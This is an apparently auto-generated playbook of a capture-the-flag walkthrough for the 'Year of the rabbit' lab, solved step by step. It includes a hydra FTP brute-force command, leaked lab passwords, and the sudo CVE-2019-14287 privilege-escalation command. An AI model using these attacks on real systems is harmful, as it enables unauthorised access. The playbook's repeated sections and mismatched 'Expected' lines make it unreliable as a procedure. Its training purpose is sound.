# Year of the rabbit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BF2EE304165A8229`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Year of the rabbit.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Year%20of%20the%20rabbit.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** Unknown
**Difficulty:** 

## Description

{target_ip}/assets/style.css -> *Nice to see someone checking the stylesheets. Take a look at the page: /sup3r_s3cr3t_fl4g.php*

## Concept

{target_ip}/assets/style.css -> *Nice to see someone checking the stylesheets. Take a look at the page: /sup3r_s3cr3t_fl4g.php*

## Objective

Reproduce the documented solution for Year of the rabbit and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- burpsuite
- hydra
- ftp
- ssh

## Tools

gobuster, burpsuite, strings, hydra, dcode

## Phases

### analysis: burpsuite

Go to {target_ip}/sup3r_s3cr3t_fl4g.php then enabled burp with foxyproxy foxyproxy config* -> title: burp , proxy type:http, proxy ip: 127.0.0.1, port:8080 save burpsuite ->* proxy/ intercept: on , forward ==GET /intermediary.php?hidden_directory=/WExYY2Cv-qU HTTP/1.1== go to /WExYY2Cv-qU* -> download img Eh, you've earned this. Username for FTP is ftpuser One of these is the password: <REDACTED_SECRET> 1618B0AUshw1M A56IpIl%1s02u vTFbDzX9&Nmu? FfF~sfu^UQZmT 8FF?iKO27b~V0 ua4W~2-@y7dE$ 3j39aMQQ7xFX

```bash
strings Hot_Babe.png
```

### analysis: hydra

==[21][ftp] host: {target_ip} login: ftpuser password: <REDACTED_SECRET>

```bash
hydra -l ftpuser -P /home/kali/Downloads/year_rabbit/pass.lst {target_ip} ftp
```

**Expected:** nano pass.lst

### analysis: ftp

brainfuck decode [ ->+++ +++++ ++ +++.++ +++++++ +.- .++ ++ +++. ----- -- ----- --.--- -- -.+ +++++ ++ +++++ .++++ +++.- --.---- ----- -- ----- ----. ---.++++ +++++++ +++.+++ ++ .+ +++++.. ++++. ----- ---.+ . ------- -.--- ------- --.--- .+++ +++.+ ++ +++++ +.++++ .- ----- -- ----- -.+++ ++++.--- -- ---.-- ------. +++ +++++ . ---- ------- -.+++ +.++ +++++ . --- -- ---.- ----. < ==User: eli Password: <REDACTED_SECRET>

**Expected:** ftp {target_ip}
...
get Eli's_Creds.txt

### analysis: ssh

It should be at least 60 characters long! Not just MniVCQVhQHUNI Honestly! Yours sincerely Root pass: MniVCQVhQHUNI

```bash
find -name s3cr3t 2>/dev/null
```

**Expected:** su gwendoline

### analysis: ssh (command 2)

It should be at least 60 characters long! Not just MniVCQVhQHUNI Honestly! Yours sincerely Root pass: MniVCQVhQHUNI

```bash
cd /usr/games/s3cr3t
```

**Expected:** su gwendoline

### analysis: ssh (command 3)

It should be at least 60 characters long! Not just MniVCQVhQHUNI Honestly! Yours sincerely Root pass: MniVCQVhQHUNI

```bash
cat .th1s_m3ss4ag3_15_f0r_gw3nd0l1n3_0nly!
```

**Expected:** su gwendoline

### analysis: pirv esc

==(ALL, !root) NOPASSWD: /usr/bin/vi /home/gwendoline/user.txt== sudo-cve-2019-14287 What is the root flag? *<REDACTED_FLAG>*

Documented artifact:
whoami

**Expected:** sudo -l
...
sudo -u#-1 /usr/bin/vi /home/gwendoline/user.txt

### analysis: pirv esc (command 2)

==(ALL, !root) NOPASSWD: /usr/bin/vi /home/gwendoline/user.txt== sudo-cve-2019-14287 What is the root flag? *<REDACTED_FLAG>*

```bash
cat /root/root.txt
```

**Expected:** sudo -l
...
sudo -u#-1 /usr/bin/vi /home/gwendoline/user.txt

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Year of the rabbit.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Year%20of%20the%20rabbit.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
